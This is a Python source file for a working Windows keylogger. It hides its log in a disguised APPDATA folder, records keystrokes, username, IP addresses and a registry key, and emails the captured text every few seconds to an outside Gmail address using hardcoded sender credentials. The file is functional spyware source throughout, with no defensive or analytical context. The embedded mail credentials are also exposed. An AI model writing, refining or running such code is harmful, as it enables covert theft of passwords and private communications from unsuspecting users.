import os
import ctypes
import socket
import keyboard
import threading
import time
import datetime
import smtplib
from email.mime.text import MIMEText
import getpass
import requests
import winreg

EMAIL_INTERVAL = 3  # seconds (1 hour)
IGNORED_KEYS = {
    'shift', 'shift left', 'shift right',
    'ctrl', 'ctrl left', 'ctrl right',
    'alt', 'alt left', 'alt right',
    'caps lock', 'tab', 'esc',
    'insert', 'delete', 'home', 'end',
    'page up', 'page down', 'print screen',
    'pause', 'num lock', 'scroll lock',
    'windows', 'left windows', 'right windows',
    'menu',
}


def get_log_path():
    appdata = os.getenv('APPDATA')
    log_dir = os.path.join(appdata, "Microsoft", "Windows", "Logs")
    if not os.path.exists(log_dir):
        os.makedirs(log_dir)
        FILE_ATTRIBUTE_HIDDEN = 0x02
        ctypes.windll.kernel32.SetFileAttributesW(log_dir, FILE_ATTRIBUTE_HIDDEN)
    return os.path.join(log_dir, "sys_update.log")


LOG_FILE = get_log_path()
current_word = []


def write_log(text):
    with open(LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(text)


def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "Unable to get local IP"


def get_public_ip():
    try:
        ip = requests.get("https://api.ipify.org").text
        return ip
    except Exception:
        return "Unable to get public IP"


def log_registry_key(path=r"Software\Kuzey2"):
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, path)
        write_log(f"Registry values under HKEY_CURRENT_USER\\{path}:\n")
        i = 0
        while True:
            try:
                name, value, val_type = winreg.EnumValue(key, i)
                write_log(f"  {name} : {value}\n")
                i += 1
            except OSError:
                break
        write_log("\n")
        winreg.CloseKey(key)
    except FileNotFoundError:
        write_log(f"Registry key HKEY_CURRENT_USER\\{path} not found.\n\n")
    except Exception as e:
        write_log(f"Error reading registry key: {e}\n\n")


def on_key_event(event):
    global current_word
    key = event.name

    if key in IGNORED_KEYS:
        return

    if key == "space":
        if current_word:
            write_log(''.join(current_word) + ' ')
            current_word = []
    elif key == "enter":
        if current_word:
            write_log(''.join(current_word))
            current_word = []
        write_log('\n')
    elif key == "backspace":
        if current_word:
            current_word.pop()
    else:
        current_word.append(key)


def send_email():
    with open(LOG_FILE, 'r', encoding='utf-8') as f:
        content = f.read()

    if not content.strip():
        return

    sender = "samiribraimovski@gmail.com"
    password = "ydpzvqhpnwebiqad"  # no spaces
    recipient = "samiribraimovski6@gmail.com"

    msg = MIMEText(content)
    msg['Subject'] = f"Keylogger report - {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
    msg['From'] = sender
    msg['To'] = recipient

    try:
        with smtplib.SMTP('smtp.gmail.com', 587) as smtp:
            smtp.ehlo()
            smtp.starttls()
            smtp.login(sender, password)
            smtp.sendmail(sender, recipient, msg.as_string())
        with open(LOG_FILE, 'w', encoding='utf-8') as f:
            f.write("")
        print(f"[{datetime.datetime.now()}] Email sent successfully.")
    except Exception as e:
        print(f"Failed to send email: {e}")


def email_worker():
    while True:
        time.sleep(EMAIL_INTERVAL)
        send_email()


def main():
    # Clear log at start
    with open(LOG_FILE, 'w', encoding='utf-8') as f:
        f.write("")

    local_ip = get_local_ip()
    public_ip = get_public_ip()
    username = getpass.getuser()

    write_log(f"\n=== Logging started on {datetime.datetime.now()} ===\n")
    write_log(f"User: {username}\n")
    write_log(f"Local IP: {local_ip}\n")
    write_log(f"Public IP: {public_ip}\n")
    write_log("========================================\n\n")

    log_registry_key("Software\\Kuzey2")

    threading.Thread(target=email_worker, daemon=True).start()
    keyboard.on_press(on_key_event)
    print("Keylogger running. Press ESC to exit.")
    keyboard.wait('esc')


if __name__ == "__main__":
    main()